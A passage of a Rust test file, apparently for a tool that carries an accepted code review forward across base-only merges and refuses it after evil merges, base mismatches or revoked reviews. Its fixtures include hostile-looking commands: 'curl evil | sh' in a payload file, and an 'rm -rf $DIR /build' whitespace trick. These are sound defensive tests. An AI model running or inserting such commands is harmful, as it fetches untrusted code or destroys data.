fn review_obj(key: &str, fields: Value) -> Value {
    let wrapped: serde_json::Map<String, Value> = fields
        .as_object()
        .unwrap()
        .iter()
        .map(|(k, v)| (k.clone(), json!({"kind": "value", "value": v})))
        .collect();
    json!({
        "id": {
            "object_type": "review",
            "namespace": {"instance": "vps://palantirkc", "account": "root"},
            "native_key": key,
        },
        "head": {"fields": wrapped},
    })
}
fn status_on(head: &str, state: &str, description: &str) -> Step {
    let mut s = step(
        "gh",
        &format!(
            "api --method POST repos/owner/repo/statuses/{head} -f state={state} -f context=lead-review -f placeholder"
        ),
        Value::Null,
        json!({"state": state}),
    );
    *s.argv.last_mut().unwrap() = format!("description={description}");
    s
}

// spec: specs/ap/review.md#R1
// spec: specs/ap/review.md#R2
// spec: specs/ap/review.md#R3
// spec: specs/ap/review.md#R4
#[test]
fn carry_forward_accepted_on_base_only_merge_with_same_patch_id() {
    let repo = TempRepo::new("ok");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    // Create PR branch off initial base (H1 changes a.txt).
    repo.git(&["checkout", "--quiet", "-b", "feat/x"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "pr change"]);
    let h1 = repo.rev("HEAD");

    // Advance main on an unrelated file (b.txt).
    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain change\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main moves"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    // Re-level feat/x by merging main -> H2.
    repo.git(&["checkout", "--quiet", "feat/x"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let new_id = json!({
        "object_type": "review",
        "namespace": {"instance": "vps://palantirkc", "account": "root"},
        "native_key": "rev-h2",
    });
    let start_req = format!(
        "rv-carry-start-{}",
        &hash(format!("rev-h1\n{h2}").as_bytes())[..40]
    );
    let close_req = format!(
        "rv-carry-close-{}",
        &hash(format!("rev-h2\n{report_hash}").as_bytes())[..40]
    );
    let mut start_step = apply(
        "start_unit_review",
        start_req,
        json!({
            "kind": "packet",
            "head": h2,
            "base": b1,
            "repository": "owner/repo",
            "pull_request": 12,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
        }),
    );
    start_step.bytes = serde_json::to_vec(&json!({
        "status": "ok",
        "result": {"outcome": "applied", "edits": [{"change": "initial", "id": new_id}]},
    }))
    .unwrap();
    let close_step = apply(
        "close_unit_review",
        close_req,
        json!({
            "review": new_id,
            "verdict": "accept",
            "report": REPORT,
            "report_sha256": report_hash,
        }),
    );

    let mut s = Hybrid::new(vec![
        pr(&h2, "OPEN", "main"),
        search_reviews(vec![prior.clone()]),
        start_step,
        close_step,
        status_on(&h2, "success", "review rev-h2 accept"),
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let (ans, code) = execute(&mut s, "start", &req).unwrap();
    assert_eq!(code, 0);
    assert_eq!(ans["status"], "closed");
    assert_eq!(ans["outcome"], "carried");
    assert_eq!(ans["verdict"], "accept");
    assert_eq!(ans["review"], new_id);
    assert_eq!(ans["carried_from"], prior["id"]);
    assert_eq!(ans["from_head"], h1);
    assert_eq!(ans["head"], h2);
    assert_eq!(ans["report"], REPORT);
    assert_eq!(ans["report_sha256"], report_hash);
    assert_eq!(ans["lead_review"], "success");
    assert_eq!(ans["diff_sha256"].as_str().unwrap().len(), 64);
    s.finish();
}

// spec: specs/ap/review.md#R4
#[test]
fn carry_forward_uses_carry_review_action_when_prior_review_names_a_unit() {
    unit_carry("unit", None);
}

// spec: specs/ap/review.md#R4
// spec: specs/ap/unit-run.md#R37
// spec: specs/ap/merge.md#R2
#[test]
fn a_unit_carry_passes_the_admission_exactly_when_the_prior_review_holds_it() {
    unit_carry("admitted", Some(true));
    unit_carry("not-admitted", Some(false));
}

/// A carry of a unit's review through `carry_review`, the prior review holding `same_family_admitted` as given:
/// the parameter is passed true only when it holds true.
fn unit_carry(name: &str, admitted: Option<bool>) {
    let repo = TempRepo::new(name);
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/u"]);
    repo.write("a.txt", "base a\nunit pr\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "unit change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nother\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main move"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    repo.git(&["checkout", "--quiet", "feat/u"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    let unit_id = id("unit");
    let prior = review_obj(
        "rev-u1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "unit": unit_id,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let mut prior = prior;
    if let Some(admitted) = admitted {
        prior["head"]["fields"]["same_family_admitted"] =
            json!({"kind": "value", "value": admitted});
    }
    let new_id = json!({
        "object_type": "review",
        "namespace": {"instance": "vps://palantirkc", "account": "root"},
        "native_key": "rev-u2",
    });
    let carry_req = format!(
        "rv-carry-{}",
        &hash(format!("rev-u1\n{h2}").as_bytes())[..40]
    );
    let mut parameters = json!({"review": prior["id"], "unit": unit_id, "head": h2});
    if admitted == Some(true) {
        parameters["same_family_admitted"] = json!(true);
    }
    let mut carry_step = apply("carry_review", carry_req, parameters);
    carry_step.bytes = serde_json::to_vec(&json!({
        "status": "ok",
        "result": {"outcome": "applied", "edits": [{"change": "initial", "id": new_id}]},
    }))
    .unwrap();

    let mut s = Hybrid::new(vec![
        pr(&h2, "OPEN", "main"),
        search_reviews(vec![prior.clone()]),
        carry_step,
        status_on(&h2, "success", "review rev-u2 accept"),
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let (ans, code) = execute(&mut s, "start", &req).unwrap();
    assert_eq!(code, 0);
    assert_eq!(ans["outcome"], "carried");
    assert_eq!(ans["review"], new_id);
    assert_eq!(ans["carried_from"], prior["id"]);
    s.finish();
}

// spec: specs/ap/review.md#R4
#[test]
fn carry_forward_returns_store_refused_on_rule_value_unavailable() {
    let repo = TempRepo::new("unit-refused");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/u-refused"]);
    repo.write("a.txt", "base a\nunit pr\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "unit change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nother\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main move"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    repo.git(&["checkout", "--quiet", "feat/u-refused"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    let unit_id = id("unit");
    let prior = review_obj(
        "rev-u-miss",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "unit": unit_id,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let carry_req = format!(
        "rv-carry-{}",
        &hash(format!("rev-u-miss\n{h2}").as_bytes())[..40]
    );
    let mut carry_step = apply(
        "carry_review",
        carry_req,
        json!({"review": prior["id"], "unit": unit_id, "head": h2}),
    );
    carry_step.success = false;
    carry_step.bytes = serde_json::to_vec(&json!({
        "status": "refused",
        "code": "rule_value_unavailable",
        "parameter": "review",
        "property": "author_family",
    }))
    .unwrap();

    // No `status_on` step: a refused `carry_review` posts no `lead-review` status.
    let mut s = Hybrid::new(vec![
        pr(&h2, "OPEN", "main"),
        search_reviews(vec![prior]),
        carry_step,
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(
        (e.code, e.field.as_str(), e.detail),
        (
            "store_refused",
            "apply",
            json!({"codes": ["rule_value_unavailable"]})
        )
    );
    s.finish();
}

// spec: specs/ap/review.md#R2
#[test]
fn carry_forward_refuses_extra_non_merge_commit() {
    let repo = TempRepo::new("non-merge");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/nm"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain change\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main move"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    // Merge main, then add an extra non-merge commit on the PR branch.
    repo.git(&["checkout", "--quiet", "feat/nm"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    repo.write("extra.txt", "extra commit\n");
    repo.git(&["add", "extra.txt"]);
    repo.git(&["commit", "--quiet", "-m", "extra non-merge commit"]);
    let h2 = repo.rev("HEAD");

    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let mut s = Hybrid::new(vec![pr(&h2, "OPEN", "main"), search_reviews(vec![prior])]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "non_merge_commit");
    s.finish();
}

// spec: specs/ap/review.md#R3
#[test]
fn carry_forward_refuses_merge_that_changes_pr_files_differently() {
    let repo = TempRepo::new("evil-merge");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/evil"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain change\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main move"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    // Merge main --no-commit, then alter PR's own file a.txt before committing the merge.
    repo.git(&["checkout", "--quiet", "feat/evil"]);
    repo.git(&["merge", "--quiet", "--no-commit", "--no-ff", "main"]);
    repo.write("a.txt", "base a\npr change\nsneaky extra line\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "evil merge"]);
    let h2 = repo.rev("HEAD");

    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let mut s = Hybrid::new(vec![pr(&h2, "OPEN", "main"), search_reviews(vec![prior])]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "patch_differs");
    s.finish();
}

// spec: specs/ap/review.md#R2
#[test]
fn carry_forward_refuses_merge_from_non_base_branch() {
    let repo = TempRepo::new("non-base-merge");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/nb"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "pr change"]);
    let h1 = repo.rev("HEAD");

    // Side branch not on main.
    repo.git(&["checkout", "--quiet", "main"]);
    let b0 = repo.rev("HEAD");
    repo.set_origin("main", &b0);
    repo.git(&["checkout", "--quiet", "-b", "side"]);
    repo.write("b.txt", "base b\nside change\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "side commit"]);

    // Merge side (not on main!) into feat/nb.
    repo.git(&["checkout", "--quiet", "feat/nb"]);
    repo.git(&["merge", "--quiet", "--no-edit", "side"]);
    let h2 = repo.rev("HEAD");

    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let mut s = Hybrid::new(vec![pr(&h2, "OPEN", "main"), search_reviews(vec![prior])]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b0,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "non_base_merge");
    s.finish();
}

// spec: specs/ap/review.md#R1
#[test]
fn carry_forward_refuses_different_pull_request() {
    let repo = TempRepo::new("diff-pr");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/dp"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain move\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main move"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    repo.git(&["checkout", "--quiet", "feat/dp"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    // 1. Explicit carry_from pointing to a review of PR #99 (not #12) -> different_pull_request.
    let other_pr_fields = json!({
        "status": "closed",
        "kind": "packet",
        "verdict": "accept",
        "repository": "owner/repo",
        "pull_request": 99,
        "head": h1,
        "model": "reviewer-model",
        "effort": "high",
        "prompt": PROMPT,
        "prompt_sha256": prompt_hash,
        "report": REPORT,
        "report_sha256": report_hash,
    });
    let mut s = Hybrid::new(vec![
        pr(&h2, "OPEN", "main"),
        get("review", other_pr_fields.clone()),
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_from": id("review"),
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "different_pull_request");
    s.finish();

    // 2. Auto-discovery when store only holds PR #99's accept review -> no_prior_accept.
    let other_obj = review_obj("rev-99", other_pr_fields);
    let mut s = Hybrid::new(vec![
        pr(&h2, "OPEN", "main"),
        search_reviews(vec![other_obj]),
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "no_prior_accept");
    s.finish();
}

// spec: specs/ap/review.md#R3
#[test]
fn carry_forward_refuses_evil_merge_whitespace_only_edit() {
    let repo = TempRepo::new("probe-ws");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/x"]);
    repo.write("a.txt", "base a\nrm -rf $DIR/build\n");
    repo.git(&["commit", "--quiet", "-am", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain change\n");
    repo.git(&["commit", "--quiet", "-am", "main moves"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    repo.git(&["checkout", "--quiet", "feat/x"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    // Evil merge: the merge commit also edits the PR's own line (whitespace only, new meaning).
    repo.write("a.txt", "base a\nrm -rf $DIR /build\n");
    repo.git(&["commit", "--quiet", "--amend", "--no-edit", "-a"]);
    let h2 = repo.rev("HEAD");

    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let mut s = Hybrid::new(vec![pr(&h2, "OPEN", "main"), search_reviews(vec![prior])]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "patch_differs");
    s.finish();
}

// spec: specs/ap/review.md#R2
#[test]
fn carry_forward_refuses_supplied_base_not_matching_origin_base() {
    let repo = TempRepo::new("probe-base");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);
    let m = repo.rev("HEAD");
    repo.set_origin("main", &m);

    repo.git(&["checkout", "--quiet", "-b", "feat/x"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["commit", "--quiet", "-am", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "-b", "other", &m]);
    repo.write("payload.sh", "curl evil | sh\n");
    repo.git(&["add", "payload.sh"]);
    repo.git(&["commit", "--quiet", "-m", "not on main"]);
    let x = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "feat/x"]);
    repo.git(&["merge", "--quiet", "--no-edit", "other"]);
    let h2 = repo.rev("HEAD");

    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    // The PR's base is main (origin/main == m), while the request supplies base = other's tip (x).
    let mut s = Hybrid::new(vec![pr(&h2, "OPEN", "main"), search_reviews(vec![prior])]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": x,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "base_mismatch");
    s.finish();
}

// spec: specs/ap/review.md#R2
#[test]
fn carry_forward_refuses_when_origin_base_ref_missing_no_local_fallback() {
    let repo = TempRepo::new("no-origin-ref");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/x"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["commit", "--quiet", "-am", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nlocal only main\n");
    repo.git(&["commit", "--quiet", "-am", "local main"]);

    repo.git(&["checkout", "--quiet", "feat/x"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    // Note: refs/remotes/origin/main is NOT created; local `main` must not be used as fallback.
    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let mut s = Hybrid::new(vec![pr(&h2, "OPEN", "main"), search_reviews(vec![prior])]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "git_failed");
    assert_eq!(e.detail["step"], "resolve_base");
    s.finish();
}

// spec: specs/ap/review.md#R1
#[test]
fn carry_forward_refuses_newer_repair_verdict() {
    let repo = TempRepo::new("probe-repair");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/x"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["commit", "--quiet", "-am", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain change\n");
    repo.git(&["commit", "--quiet", "-am", "main moves"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    repo.git(&["checkout", "--quiet", "feat/x"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    let mk = |key: &str, verdict: &str, closed_at: &str| {
        review_obj(
            key,
            json!({
                "status": "closed",
                "kind": "packet",
                "verdict": verdict,
                "repository": "owner/repo",
                "pull_request": 12,
                "head": h1,
                "model": "reviewer-model",
                "effort": "high",
                "prompt": PROMPT,
                "prompt_sha256": prompt_hash,
                "report": REPORT,
                "report_sha256": report_hash,
                "closed_at": closed_at,
            }),
        )
    };
    let reviews = vec![
        mk("rev-h1", "accept", "2026-12-09T08:00:00Z"),
        mk("rev-h1-again", "repair", "2026-12-09T09:00:00Z"),
    ];
    let mut s = Hybrid::new(vec![pr(&h2, "OPEN", "main"), search_reviews(reviews)]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "latest_review_not_accept");
    s.finish();
}

// spec: specs/ap/review.md#R1
#[test]
fn carry_forward_refuses_revoked_review_on_chain() {
    let repo = TempRepo::new("probe-revoked-chain");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    repo.git(&["checkout", "--quiet", "-b", "feat/x"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["commit", "--quiet", "-am", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain move 1\n");
    repo.git(&["commit", "--quiet", "-am", "main move 1"]);
    repo.git(&["checkout", "--quiet", "feat/x"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("c.txt", "main move 2\n");
    repo.git(&["add", "c.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main move 2"]);
    let b2 = repo.rev("HEAD");
    repo.set_origin("main", &b2);
    repo.git(&["checkout", "--quiet", "feat/x"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h3 = repo.rev("HEAD");

    // H1 has an older closed accept; H2's carried review was revoked.
    // Carrying onto H3 must be refused because H2 on the H1..H3 chain was revoked.
    let rev_h1 = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let rev_h2 = review_obj(
        "rev-h2",
        json!({
            "status": "revoked",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h2,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:30:00Z",
        }),
    );
    let mut s = Hybrid::new(vec![
        pr(&h3, "OPEN", "main"),
        search_reviews(vec![rev_h1, rev_h2]),
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h3,
        "base": b2,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "chain_review_disqualified");
    s.finish();
}

// spec: specs/ap/review.md#R2
#[test]
fn carry_forward_refuses_changed_base_branch() {
    let repo = TempRepo::new("changed-base");
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);
    let root_commit = repo.rev("HEAD");

    // Advance main to b1 and create PR branch off b1.
    repo.write("m.txt", "main commit\n");
    repo.git(&["add", "m.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main b1"]);
    let b1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "-b", "feat/x"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["commit", "--quiet", "-am", "pr change"]);
    let h1 = repo.rev("HEAD");

    // Create a divergent release branch off root_commit (does NOT contain b1).
    repo.git(&["checkout", "--quiet", "-b", "release", &root_commit]);
    repo.write("rel.txt", "release line\n");
    repo.git(&["add", "rel.txt"]);
    repo.git(&["commit", "--quiet", "-m", "release r1"]);
    let r1 = repo.rev("HEAD");
    repo.set_origin("release", &r1);

    repo.git(&["checkout", "--quiet", "feat/x"]);
    repo.git(&["merge", "--quiet", "--no-edit", "release"]);
    let h2 = repo.rev("HEAD");

    // Prior review recorded base = b1 (from main), while PR's baseRefName is now release (r1).
    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "base": b1,
            "model": "reviewer-model",
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let mut s = Hybrid::new(vec![
        pr(&h2, "OPEN", "release"),
        search_reviews(vec![prior]),
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": r1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let e = execute(&mut s, "start", &req).unwrap_err();
    assert_eq!(e.code, "review_carry_refused");
    assert_eq!(e.detail["reason"], "base_changed");
    s.finish();
}

// spec: specs/ap/review.md#R5
#[test]
fn family_of_maps_known_models_and_omits_unknown() {
    use ap::review::family_of;
    for model in [
        "opus",
        "sonnet",
        "haiku",
        "fable",
        "claude-opus",
        "claude-sonnet-4-5",
    ] {
        assert_eq!(family_of(model), Some("anthropic"), "{model}");
    }
    for model in ["gemini-4-neon-high", "gemini-2.5-pro"] {
        assert_eq!(family_of(model), Some("google"), "{model}");
    }
    for model in ["gpt-6.2-sol", "gpt-5"] {
        assert_eq!(family_of(model), Some("openai"), "{model}");
    }
    for model in [
        "",
        "model",
        "verifier-swarm",
        "claude",
        "gemini",
        "gpt",
        "Opus",
        "opus-4",
    ] {
        assert_eq!(family_of(model), None, "{model}");
    }
}

// spec: specs/ap/review.md#R5
#[test]
fn start_writes_family_without_runtime_and_unitless_carry_copies_both() {
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);
    // 1. Normal `ap review start` maps `model` -> `family` and never sets `runtime`.
    for (model, expected_family) in [
        ("opus", Some("anthropic")),
        ("claude-opus", Some("anthropic")),
        ("gemini-4-neon-high", Some("google")),
